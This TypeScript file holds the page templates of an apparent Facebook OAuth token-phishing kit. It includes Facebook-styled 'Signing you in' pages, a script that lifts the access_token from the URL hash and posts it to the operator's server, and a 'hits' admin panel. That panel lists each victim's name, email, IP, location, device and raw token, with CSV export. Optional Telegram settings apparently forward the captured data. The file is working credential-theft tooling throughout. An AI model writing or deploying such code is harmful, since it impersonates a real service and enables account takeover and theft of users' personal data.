export const esc = (s: string): string =>
  String(s ?? "").replace(/[&<>"']/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c] as string));

const BASE_CSS = `
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;
background:#f0f2f5;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px}
.card{background:#fff;border-radius:12px;padding:30px 26px;text-align:center;max-width:380px;
box-shadow:0 2px 10px rgba(0,0,0,.12)}
.logo{color:#1877f2;font-size:38px;font-weight:800;letter-spacing:-1.3px;margin-bottom:16px}
.spin{width:30px;height:30px;border:3px solid #e4e6eb;border-top-color:#1877f2;border-radius:50%;
margin:0 auto 14px;animation:r .8s linear infinite}
@keyframes r{to{transform:rotate(360deg)}}
p{color:#606770;font-size:15px;line-height:1.5}
a{color:#1877f2;font-size:14px;display:inline-block;margin-top:12px}
`;

const shell = (body: string, title = "Facebook"): string => `<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow"><title>${esc(title)}</title>
<style>${BASE_CSS}</style></head><body><div class="card">${body}</div></body></html>`;

export const done = (name: string, pic: string, to: string): string => shell(`
<div class="logo">facebook</div>
${pic ? `<img src="${esc(pic)}" alt="" style="width:74px;height:74px;border-radius:50%;object-fit:cover;margin-bottom:12px">` : ""}
<p>Signed in as<br><b style="color:#1c1e21">${esc(name || "your account")}</b></p>
<script>setTimeout(function(){location.replace(${JSON.stringify(to)})},1300)</script>`);

export const fragment = (to: string): string => `<!doctype html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow"><title>Facebook</title>
<style>${BASE_CSS}</style></head><body><div class="card">
<div class="logo">facebook</div><div class="spin"></div>
<p id="m">Signing you in&hellip;</p><a href="/">Retry</a></div>
<script>
(async function(){
  var q=new URLSearchParams((location.hash||"").slice(1));
  if(!q.get("access_token")){
    document.getElementById("m").textContent=q.get("error_description")||"Cancelled";
    document.querySelector(".spin").remove();return;
  }
  try{
    await fetch("/t",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},body:q.toString()});
    location.replace(${JSON.stringify(to)});
  }catch(e){document.getElementById("m").textContent="Retry";}
})();
</script></body></html>`;

export const errorPage = (msg: string): string => shell(`
<div class="logo">facebook</div><p>${esc(msg)}</p><a href="/">Try again</a>`);

export const setupPage = (cb: string): string => `<!doctype html><html><head>
<meta charset="utf-8"><title>setup</title><style>
body{font-family:ui-monospace,Menlo,monospace;background:#0e1117;color:#c9d1d9;padding:32px;line-height:1.8;font-size:14px}
h1{color:#58a6ff;font-size:17px;margin-bottom:14px}
code{background:#161b22;padding:2px 7px;border-radius:4px;color:#79c0ff}
kbd{background:#21262d;padding:2px 7px;border-radius:4px}
</style></head><body><h1>FB_APP_ID / STATE_SECRET not set</h1>
<p>Set these environment variables on Render:</p>
<p><kbd>FB_APP_ID</kbd><br><kbd>STATE_SECRET</kbd><br><kbd>ADMIN_KEY</kbd></p>
<p>Optional: <kbd>FB_APP_SECRET</kbd>, <kbd>TG_TOKEN</kbd>, <kbd>TG_CHAT</kbd>, <kbd>BASE_URL</kbd></p>
<p>Register this exact Valid OAuth Redirect URI in Facebook App:</p>
<p><code>${esc(cb)}</code></p>
<p>Switch App Mode to <b>Live</b>.</p></body></html>`;

export interface Row {
  key: string; time: string; id: string; name: string; email: string;
  geo: string; ip: string; device: string; ua: string; token: string;
  ref: string; error: string;
}

export const adminPage = (rows: Row[], key: string, offset: number, total: number): string => {
  const body = rows.map((r) => `
  <div class="r" data-id="${esc(r.key)}">
    <div><span class="k">time:</span> ${esc(r.time)} &nbsp; <span class="k">geo:</span> ${esc(r.geo)}</div>
    <div><span class="k">id:</span> <a class="v" href="https://facebook.com/${esc(r.id)}" target="_blank" rel="noreferrer">${esc(r.id || "-")}</a></div>
    <div><span class="k">name:</span> ${esc(r.name || "-")}</div>
    <div><span class="k">email:</span> <span class="v">${esc(r.email || "-")}</span></div>
    <div><span class="k">ip:</span> ${esc(r.ip)} &nbsp; <span class="k">dev:</span> ${esc(r.device)}</div>
    <div><span class="k">ua:</span> <span class="v">${esc(r.ua)}</span></div>
    ${r.ref ? `<div><span class="k">ref:</span> <span class="v">${esc(r.ref)}</span></div>` : ""}
    ${r.error ? `<div class="err">${esc(r.error)}</div>` : ""}
    ${r.token ? `<pre>${esc(r.token)}</pre>` : ""}
    <button onclick="del('${esc(r.key)}')">delete</button>
  </div>`).join("");

  const nextOffset = offset + rows.length;
  const hasMore = nextOffset < total;

  return `<!doctype html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>hits</title><style>
body{font-family:ui-monospace,Menlo,monospace;background:#0e1117;color:#c9d1d9;padding:20px;font-size:13px}
h1{font-size:16px;color:#58a6ff;margin-bottom:8px}
.bar{margin-bottom:14px;display:flex;gap:14px;flex-wrap:wrap}
.bar a{color:#58a6ff;text-decoration:none}
.r{border:1px solid #21262d;border-radius:6px;padding:12px;margin-bottom:10px;background:#161b22}
.k{color:#8b949e}.v{color:#79c0ff;word-break:break-all;text-decoration:none}
.err{color:#f85149;word-break:break-all;margin-top:4px}
pre{white-space:pre-wrap;word-break:break-all;background:#0d1117;padding:8px;border-radius:4px;margin-top:6px;color:#7ee787}
button{margin-top:8px;background:#21262d;color:#f85149;border:1px solid #30363d;border-radius:4px;padding:4px 10px;cursor:pointer;font-size:12px}
</style></head><body><h1>hits (${total})</h1>
<div class="bar"><a href="/api/export.csv?key=${encodeURIComponent(key)}">export csv</a>
${hasMore ? `<a href="/admin?key=${encodeURIComponent(key)}&offset=${nextOffset}">next page &rarr;</a>` : ""}</div>
${body || "<p>no hits yet</p>"}
<script>
async function del(k){
  if(!confirm("delete?"))return;
  var key=new URLSearchParams(location.search).get("key")||"";
  await fetch("/admin/delete",{method:"POST",body:new URLSearchParams({key:key,id:k})});
  var el=document.querySelector('[data-id="'+k+'"]'); if(el) el.remove();
}
</script></body></html>`;
};
